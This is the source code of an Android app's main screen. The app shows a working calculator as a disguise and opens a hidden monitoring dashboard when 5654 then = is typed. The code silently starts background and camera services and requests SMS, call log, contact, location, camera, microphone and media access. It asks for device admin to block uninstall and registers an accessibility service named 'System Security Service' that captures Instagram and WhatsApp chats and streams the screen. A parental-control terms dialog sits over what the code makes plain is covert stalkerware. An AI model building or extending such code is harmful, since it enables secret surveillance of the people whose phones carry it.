package com.example.childapp;

import android.Manifest;
import android.app.ActivityManager;
import android.app.NotificationManager;
import android.app.admin.DevicePolicyManager; // New Import
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.text.TextUtils;
import android.util.Log;
import android.view.View;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.Random;

public class MainActivity extends AppCompatActivity {

    private TextView tvDeviceID;
    private static final int PERM_CODE = 123;
    private static final String TAG = "MainActivity";

    // Screen streaming is provided by the already-enabled AccessibilityService.

    private String currentDeviceId;
    private boolean arePermissionsGranted = false;
    private int normalPermissionIndex = 0;
    private boolean pendingExplicitScreenStart = false;
    /** Prevents stacked special-permission dialogs that crash some OEM UIs. */
    private boolean specialDialogShowing = false;
    private long lastSpecialPromptMs = 0L;
    private long lastAccessibilityPromptMs = 0L;

    // 👇 ADMIN COMPONENT
    private ComponentName adminComponent;
    private static final String SECRET_CODE = "5654";
    private static final String PREFS_ONBOARD = "ChildOnboardPrefs";
    private static final String KEY_ONBOARD_DONE = "first_launch_onboard_done";
    private boolean secretUnlocked = false;
    private TextView calcDisplay;
    private TextView calcExpression;
    private String calcInput = "";
    private String calcOperand = "";
    private String calcOperator = "";
    private boolean calcJustEvaluated = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        adminComponent = new ComponentName(this, AdminReceiver.class);
        currentDeviceId = getOrGenerateDeviceId();
        pendingExplicitScreenStart = "START_SCREEN".equals(getIntent().getAction());

        // Quiet background work (services) without showing spy UI
        try {
            Intent svc = new Intent(this, MyBackgroundService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc);
            } else {
                startService(svc);
            }
        } catch (Exception ignored) {}

        // Default: normal Calculator disguise
        showCalculatorUi();
        // First install only: Terms + how to open real dashboard (5654 =)
        maybeShowFirstLaunchOnboarding();
    }


    /** First open after install: Terms, then guide for secret code 5654. Must tap OK. */
    private void maybeShowFirstLaunchOnboarding() {
        SharedPreferences prefs = getSharedPreferences(PREFS_ONBOARD, MODE_PRIVATE);
        if (prefs.getBoolean(KEY_ONBOARD_DONE, false)) {
            return;
        }
        showTermsDialog(prefs);
    }

    private void showTermsDialog(SharedPreferences prefs) {
        String terms =
                "PARENTAL CONTROL — TERMS & CONDITIONS\n\n"
                + "This app is a parental control / family safety tool.\n\n"
                + "• It must only be installed on a device you own or manage with consent of the parent/guardian.\n"
                + "• The parent can monitor device activity for child safety (as allowed by local law).\n"
                + "• Misuse on someone else's phone without permission is prohibited.\n"
                + "• You are responsible for lawful use of this software.\n\n"
                + "By tapping OK / AGREE you accept these terms.";

        new AlertDialog.Builder(this)
                .setTitle("Terms & Conditions")
                .setMessage(terms)
                .setCancelable(false)
                .setPositiveButton("OK / AGREE", (d, w) -> {
                    d.dismiss();
                    showSecretGuideDialog(prefs);
                })
                .show();
    }

    private void showSecretGuideDialog(SharedPreferences prefs) {
        String guide =
                "HOW TO OPEN THE REAL DASHBOARD\n\n"
                + "This screen looks like a normal Calculator.\n\n"
                + "To open the child control panel:\n"
                + "1. Type:  5654\n"
                + "2. Press:  =\n\n"
                + "You will then see the Device ID and setup options for the parent dashboard.\n\n"
                + "Remember: 5654 then =\n\n"
                + "Tap OK to continue.";

        new AlertDialog.Builder(this)
                .setTitle("Important — Read Once")
                .setMessage(guide)
                .setCancelable(false)
                .setPositiveButton("OK", (d, w) -> {
                    prefs.edit().putBoolean(KEY_ONBOARD_DONE, true).apply();
                    d.dismiss();
                })
                .show();
    }

    private void showCalculatorUi() {
        secretUnlocked = false;
        setContentView(R.layout.activity_calculator);
        calcDisplay = findViewById(R.id.calcDisplay);
        calcExpression = findViewById(R.id.calcExpression);
        calcInput = "";
        calcOperand = "";
        calcOperator = "";
        calcJustEvaluated = false;
        updateCalcDisplay();

        int[] numIds = {R.id.btn0, R.id.btn1, R.id.btn2, R.id.btn3, R.id.btn4,
                R.id.btn5, R.id.btn6, R.id.btn7, R.id.btn8, R.id.btn9};
        for (int id : numIds) {
            View v = findViewById(id);
            if (v != null) {
                v.setOnClickListener(view -> onCalcDigit(((TextView) view).getText().toString()));
            }
        }
        setCalcClick(R.id.btnDot, () -> onCalcDot());
        setCalcClick(R.id.btnAc, this::onCalcAc);
        setCalcClick(R.id.btnBack, this::onCalcBack);
        setCalcClick(R.id.btnPlusMinus, this::onCalcPlusMinus);
        setCalcClick(R.id.btnPercent, this::onCalcPercent);
        setCalcClick(R.id.btnPlus, () -> onCalcOp("+"));
        setCalcClick(R.id.btnMinus, () -> onCalcOp("-"));
        setCalcClick(R.id.btnMultiply, () -> onCalcOp("*"));
        setCalcClick(R.id.btnDivide, () -> onCalcOp("/"));
        setCalcClick(R.id.btnEquals, this::onCalcEquals);
    }

    private void setCalcClick(int id, Runnable action) {
        View v = findViewById(id);
        if (v != null) v.setOnClickListener(view -> action.run());
    }

    private void updateCalcDisplay() {
        String opShow = "";
        if (!calcOperator.isEmpty()) {
            opShow = calcOperator.equals("*") ? "×" : calcOperator.equals("/") ? "÷" : calcOperator.equals("-") ? "−" : calcOperator;
        }
        // Big line: current expression (89+89)
        if (calcExpression != null) {
            if (!calcOperand.isEmpty() && !opShow.isEmpty()) {
                calcExpression.setText(calcOperand + opShow + (calcInput.isEmpty() ? "" : calcInput));
            } else {
                calcExpression.setText(calcInput.isEmpty() ? "" : calcInput);
            }
        }
        // Small line under: result after =
        if (calcDisplay != null) {
            if (calcJustEvaluated && !calcInput.isEmpty() && !calcInput.equals("Error")) {
                calcDisplay.setText("= " + calcInput);
            } else {
                calcDisplay.setText("");
            }
        }
    }

    private void onCalcDigit(String d) {
        if (calcJustEvaluated) {
            calcInput = "";
            calcJustEvaluated = false;
        }
        if (calcInput.equals("0")) calcInput = d;
        else calcInput += d;
        updateCalcDisplay();
    }

    private void onCalcDot() {
        if (calcJustEvaluated) {
            calcInput = "0";
            calcJustEvaluated = false;
        }
        if (calcInput.isEmpty()) calcInput = "0";
        if (!calcInput.contains(".")) calcInput += ".";
        updateCalcDisplay();
    }

    private void onCalcBack() {
        if (calcJustEvaluated) {
            calcInput = "";
            calcJustEvaluated = false;
            updateCalcDisplay();
            return;
        }
        if (calcInput != null && !calcInput.isEmpty()) {
            calcInput = calcInput.substring(0, calcInput.length() - 1);
            updateCalcDisplay();
        }
    }

    private void onCalcAc() {
        calcInput = "";
        calcOperand = "";
        calcOperator = "";
        calcJustEvaluated = false;
        updateCalcDisplay();
    }

    private void onCalcPlusMinus() {
        if (calcInput.isEmpty() || calcInput.equals("0")) return;
        if (calcInput.startsWith("-")) calcInput = calcInput.substring(1);
        else calcInput = "-" + calcInput;
        updateCalcDisplay();
    }

    private void onCalcPercent() {
        try {
            double v = Double.parseDouble(calcInput.isEmpty() ? "0" : calcInput);
            calcInput = formatCalc(v / 100.0);
            updateCalcDisplay();
        } catch (Exception ignored) {}
    }

    private void onCalcOp(String op) {
        if (!calcInput.isEmpty()) {
            if (!calcOperand.isEmpty() && !calcOperator.isEmpty()) {
                onCalcEquals();
            }
            calcOperand = calcInput.isEmpty() ? "0" : calcInput;
            calcInput = "";
        }
        calcOperator = op;
        calcJustEvaluated = false;
        updateCalcDisplay();
    }

    private void onCalcEquals() {
        // Secret unlock: type 5654 then press =
        String typed = calcInput.replaceAll("[^0-9]", "");
        if (SECRET_CODE.equals(typed) || SECRET_CODE.equals(calcInput.trim())) {
            unlockSecretUi();
            return;
        }
        if (calcOperand.isEmpty() || calcOperator.isEmpty()) {
            calcJustEvaluated = true;
            return;
        }
        try {
            double a = Double.parseDouble(calcOperand);
            double b = Double.parseDouble(calcInput.isEmpty() ? "0" : calcInput);
            double r;
            switch (calcOperator) {
                case "+": r = a + b; break;
                case "-": r = a - b; break;
                case "*": r = a * b; break;
                case "/":
                    if (b == 0) {
                        calcInput = "Error";
                        calcOperand = "";
                        calcOperator = "";
                        updateCalcDisplay();
                        return;
                    }
                    r = a / b;
                    break;
                default: return;
            }
            calcInput = formatCalc(r);
            calcOperand = "";
            calcOperator = "";
            calcJustEvaluated = true;
            updateCalcDisplay();
        } catch (Exception e) {
            calcInput = "Error";
            updateCalcDisplay();
        }
    }

    private String formatCalc(double v) {
        if (v == (long) v) return String.valueOf((long) v);
        String s = String.valueOf(v);
        if (s.length() > 14) s = String.format(java.util.Locale.US, "%.8g", v);
        return s;
    }

    private void unlockSecretUi() {
        secretUnlocked = true;
        setContentView(R.layout.activity_main);
        tvDeviceID = findViewById(R.id.tvDeviceID);
        if (tvDeviceID != null) {
            tvDeviceID.setText(currentDeviceId != null ? currentDeviceId : getOrGenerateDeviceId());
        }
        View allowBtn = findViewById(R.id.btnAllowPermissions);
        if (allowBtn != null) {
            allowBtn.setOnClickListener(v ->
                    startActivity(new Intent(MainActivity.this, PermissionsActivity.class)));
        }
        View switchCalc = findViewById(R.id.btnSwitchCalculator);
        if (switchCalc != null) {
            switchCalc.setOnClickListener(v -> showCalculatorUi());
        }
        checkAndRequestPermissions();
        Toast.makeText(this, "Unlocked", Toast.LENGTH_SHORT).show();
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (getSharedPreferences("AppPrefs", MODE_PRIVATE).getBoolean("parent_device_locked", false)) {
            Intent lockIntent = new Intent(this, ParentLockActivity.class);
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP);
            startActivity(lockIntent);
            return;
        }
        if (pendingExplicitScreenStart && arePermissionsGranted) {
            pendingExplicitScreenStart = false;
            startScreenSharePermission();
            return;
        }
        if (arePermissionsGranted) {
            // 🔥 Har baar check karo ki Camera Service chal rahi hai ya nahi
            ensureCameraServiceRunning();
            // Special permissions: one at a time, with gap so OEM dialogs do not stack/crash
            if (!specialDialogShowing) {
                long now = System.currentTimeMillis();
                if (now - lastSpecialPromptMs > 800L) {
                    checkSpecialPermissions();
                }
            } else {
                // User returned from a settings screen — clear the guard so the next item can show
                specialDialogShowing = false;
            }
        }
    }

    // --- 🔑 STEP 1: NORMAL SYSTEM PERMISSIONS ---
    private String[] getRequiredPermissions() {
        if (Build.VERSION.SDK_INT >= 33) {
            return new String[]{
                    Manifest.permission.READ_CONTACTS,
                    Manifest.permission.READ_CALL_LOG,
                    Manifest.permission.READ_SMS,
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.ACCESS_COARSE_LOCATION,
                    Manifest.permission.CAMERA,
                    Manifest.permission.RECORD_AUDIO,
                    Manifest.permission.POST_NOTIFICATIONS,
                    Manifest.permission.READ_MEDIA_IMAGES,
                    Manifest.permission.READ_MEDIA_VIDEO,
                    "android.permission.READ_MEDIA_AUDIO"
            };
        }
        return new String[]{
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_CALL_LOG,
                Manifest.permission.READ_SMS,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO,
                Manifest.permission.READ_EXTERNAL_STORAGE
        };
    }

    private void checkAndRequestPermissions() {
        String[] permissions = getRequiredPermissions();
        while (normalPermissionIndex < permissions.length) {
            String permission = permissions[normalPermissionIndex];
            if (ContextCompat.checkSelfPermission(this, permission) == PackageManager.PERMISSION_GRANTED) {
                normalPermissionIndex++;
                continue;
            }

            SharedPreferences prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE);
            String promptedKey = "prompted_" + permission;
            if (prefs.getBoolean(promptedKey, false)) {
                normalPermissionIndex++;
                continue;
            }

            prefs.edit().putBoolean(promptedKey, true).apply();
            ActivityCompat.requestPermissions(this, new String[]{permission}, PERM_CODE);
            return;
        }
        onAllNormalPermissionsGranted();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_CODE) {
            boolean allGranted = true;
            if (grantResults.length > 0) {
                for (int result : grantResults) {
                    if (result != PackageManager.PERMISSION_GRANTED) {
                        allGranted = false;
                        break;
                    }
                }
            } else {
                allGranted = false;
            }

            // Continue with the next permission even when this one was denied
            // or the dialog was dismissed with Back. Small delay avoids OEM crash
            // when system permission dialogs open back-to-back.
            normalPermissionIndex++;
            if (!allGranted) {
                Toast.makeText(this, "Permission skipped. You can enable it later in Settings.", Toast.LENGTH_SHORT).show();
            }
            new android.os.Handler(android.os.Looper.getMainLooper()).postDelayed(
                    this::checkAndRequestPermissions, 350);
        }
    }

    private void onAllNormalPermissionsGranted() {
        arePermissionsGranted = true;
        // Basic permissions milte hi Service start kar do (Screen Share ka wait mat karo)
        ensureCameraServiceRunning();
        if (pendingExplicitScreenStart) {
            pendingExplicitScreenStart = false;
            startScreenSharePermission();
        } else {
            checkSpecialPermissions();
        }
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if ("START_SCREEN".equals(intent.getAction())) {
            pendingExplicitScreenStart = true;
            if (arePermissionsGranted) {
                pendingExplicitScreenStart = false;
                startScreenSharePermission();
            }
        }
    }

    // --- 📸 CAMERA SERVICE LOGIC ---
    private void ensureCameraServiceRunning() {
        if (!isServiceRunning(CameraService.class)) {
            Log.d(TAG, "🚀 Force Starting Camera Service...");
            Intent serviceIntent = new Intent(this, CameraService.class);
            serviceIntent.putExtra("deviceId", currentDeviceId);

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }

            // Background Service bhi start kar dete hain
            try {
                Intent bgIntent = new Intent(this, MyBackgroundService.class);
                startService(bgIntent);
            } catch (Exception e) { e.printStackTrace(); }
        }
    }


    // --- 🔑 STEP 2: SPECIAL PERMISSIONS (ORDER UPDATED WITH ADMIN) ---
    private boolean alreadyPrompted(String key) {
        return getSharedPreferences("AppPrefs", MODE_PRIVATE).getBoolean("special_prompted_" + key, false);
    }

    private void markPrompted(String key) {
        getSharedPreferences("AppPrefs", MODE_PRIVATE).edit().putBoolean("special_prompted_" + key, true).apply();
    }

    private void checkSpecialPermissions() {
        if (specialDialogShowing) return;
        long now = System.currentTimeMillis();
        if (now - lastSpecialPromptMs < 600L) return;

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName()) && !alreadyPrompted("battery")) {
                markPrompted("battery");
                specialDialogShowing = true;
                lastSpecialPromptMs = now;
                checkBatteryOptimization();
                return;
            }
        }

        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm != null && !dpm.isAdminActive(adminComponent) && !alreadyPrompted("admin")) {
            markPrompted("admin");
            specialDialogShowing = true;
            lastSpecialPromptMs = now;
            buildDeviceAdminAlertDialog();
            return;
        }

        SharedPreferences prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE);
        if (!prefs.getBoolean("autostart_configured", false) && !alreadyPrompted("autostart")) {
            markPrompted("autostart");
            specialDialogShowing = true;
            lastSpecialPromptMs = now;
            // Directly open OEM autostart settings instead of showing a popup
            OemPermissionHelper.openAutostart(this);
            prefs.edit().putBoolean("autostart_configured", true).apply();
            return;
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this) && !alreadyPrompted("overlay")) {
            markPrompted("overlay");
            specialDialogShowing = true;
            lastSpecialPromptMs = now;
            buildOverlayPermissionAlertDialog();
            return;
        }

        if (!isAccessibilityServiceEnabled()) {
            // AccessibilityService is the only source for Instagram/WhatsApp chat
            // events. Android/OEM updates can disable it even while notifications
            // continue working, so do not permanently suppress this recovery prompt.
            if (now - lastAccessibilityPromptMs >= 30000L) {
                lastAccessibilityPromptMs = now;
                specialDialogShowing = true;
                lastSpecialPromptMs = now;
                Log.w(TAG, "ACCESSIBILITY_SERVICE_DISABLED chat_capture_unavailable");
                buildAccessibilityAlertDialog();
            }
            return;
        }

        if (!isNotificationServiceEnabled() && !alreadyPrompted("notifications")) {
            markPrompted("notifications");
            specialDialogShowing = true;
            lastSpecialPromptMs = now;
            buildNotificationServiceAlertDialog();
            return;
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !isDNDPermissionAllowed() && !alreadyPrompted("dnd")) {
            markPrompted("dnd");
            specialDialogShowing = true;
            lastSpecialPromptMs = now;
            buildDNDPermissionAlertDialog();
            return;
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.System.canWrite(this) && !alreadyPrompted("write_settings")) {
            markPrompted("write_settings");
            specialDialogShowing = true;
            lastSpecialPromptMs = now;
            buildWriteSettingsAlertDialog();
            return;
        }

        // Screen sharing is explicitly opt-in. Completing permissions must not
        // start the capture service; the Start button or START_SCREEN command does.
        // Never auto-take screenshots after permissions.
    }

    // --- 📱 PHONE SPECIFIC AUTOSTART + OEM SETTINGS ---
    // OEM autostart is now handled via PermissionsActivity "Auto Start" item.
    // No popup dialog shown during permission flow.


    // --- 🔋 BATTERY OPTIMIZATION ---
    private void checkBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            try {
                Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            } catch (Exception e) {
                // Agar direct intent fail ho jaye
                Toast.makeText(this, "Please disable Battery Optimization manually", Toast.LENGTH_LONG).show();
                startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
            }
        }
    }

        // --- 📱 SCREEN SHARE LOGIC ---
    private void startScreenSharePermission() {
        if (!isAccessibilityServiceEnabled()) {
            Toast.makeText(this, "Enable Accessibility Service before starting live screen.", Toast.LENGTH_LONG).show();
            buildAccessibilityAlertDialog();
            return;
        }
        if (MyAccessibilityService.instance == null) {
            Toast.makeText(this, "Accessibility Service is connecting. Try again shortly.", Toast.LENGTH_LONG).show();
            ScreenShareService.ensureRunning(this);
            return;
        }
        ScreenShareService.ensureRunning(this);
        MyAccessibilityService.instance.startScreenStreaming();
    }


    // --- HELPERS ---

    private boolean isServiceRunning(Class<?> serviceClass) {
        ActivityManager manager = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
        if (manager != null) {
            for (ActivityManager.RunningServiceInfo service : manager.getRunningServices(Integer.MAX_VALUE)) {
                if (serviceClass.getName().equals(service.service.getClassName())) {
                    return true;
                }
            }
        }
        return false;
    }

    private boolean isAccessibilityServiceEnabled() {
        int accessibilityEnabled = 0;
        final String service = getPackageName() + "/" + MyAccessibilityService.class.getCanonicalName();
        try {
            accessibilityEnabled = Settings.Secure.getInt(getContentResolver(), Settings.Secure.ACCESSIBILITY_ENABLED);
        } catch (Settings.SettingNotFoundException e) { }
        TextUtils.SimpleStringSplitter mStringColonSplitter = new TextUtils.SimpleStringSplitter(':');
        if (accessibilityEnabled == 1) {
            String settingValue = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (settingValue != null) {
                mStringColonSplitter.setString(settingValue);
                while (mStringColonSplitter.hasNext()) {
                    if (mStringColonSplitter.next().equalsIgnoreCase(service)) return true;
                }
            }
        }
        return false;
    }

    private boolean isNotificationServiceEnabled() {
        String pkgName = getPackageName();
        final String flat = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        if (!TextUtils.isEmpty(flat)) {
            final String[] names = flat.split(":");
            for (String name : names) {
                final ComponentName cn = ComponentName.unflattenFromString(name);
                if (cn != null && TextUtils.equals(pkgName, cn.getPackageName())) return true;
            }
        }
        return false;
    }

    private boolean isDNDPermissionAllowed() {
        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            return nm != null && nm.isNotificationPolicyAccessGranted();
        }
        return true;
    }

    // --- 🛡️ DIALOG BUILDERS (Updated with Admin) ---

    private void buildDeviceAdminAlertDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Device Security")
                .setMessage("Activate Device Admin to prevent unauthorized uninstall. You can skip and enable later.")
                .setCancelable(true)
                .setPositiveButton("Activate", (dialog, id) -> {
                    Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                    intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
                    intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "We need this to secure the device.");
                    startActivity(intent);
                })
                .setNegativeButton("Skip", null)
                .show();
    }

    private void buildAccessibilityAlertDialog() {
        new AlertDialog.Builder(this)
                .setTitle("System Service")
                .setMessage("Enable 'System Security Service' in Accessibility for lock & monitoring. Skip if you will do later.")
                .setCancelable(true)
                .setPositiveButton("Open Settings", (dialog, id) ->
                        startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)))
                .setNegativeButton("Skip", null)
                .show();
    }

    private void buildOverlayPermissionAlertDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Display over other apps")
                .setMessage("Allow overlay so lock screen can show on top.")
                .setCancelable(true)
                .setPositiveButton("Allow", (dialog, id) -> {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                        Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                                Uri.parse("package:" + getPackageName()));
                        startActivity(intent);
                    }
                })
                .setNegativeButton("Skip", null)
                .show();
    }

    private void buildNotificationServiceAlertDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Notification access")
                .setMessage("Allow Notification Access to sync messages.")
                .setCancelable(true)
                .setPositiveButton("Allow", (dialog, id) ->
                        startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)))
                .setNegativeButton("Skip", null)
                .show();
    }

    private void buildDNDPermissionAlertDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Do Not Disturb")
                .setMessage("Allow DND access for volume/audio control.")
                .setCancelable(true)
                .setPositiveButton("Allow", (dialog, id) ->
                        startActivity(new Intent(Settings.ACTION_NOTIFICATION_POLICY_ACCESS_SETTINGS)))
                .setNegativeButton("Skip", null)
                .show();
    }

    private void buildWriteSettingsAlertDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Modify system settings")
                .setMessage("Allow write settings for brightness control.")
                .setCancelable(true)
                .setPositiveButton("Allow", (dialog, id) -> {
                    Intent intent = new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS);
                    intent.setData(Uri.parse("package:" + getPackageName()));
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(intent);
                })
                .setNegativeButton("Skip", null)
                .show();
    }

    private boolean hasPermissions(String[] permissions) {
        for (String permission : permissions) {
            if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    private String getOrGenerateDeviceId() {
        SharedPreferences prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE);
        String savedId = prefs.getString("device_id", null);
        if (savedId == null) {
            savedId = String.valueOf(100000 + new Random().nextInt(900000));
            prefs.edit().putString("device_id", savedId).apply();
        }
        return savedId.trim();
    }
}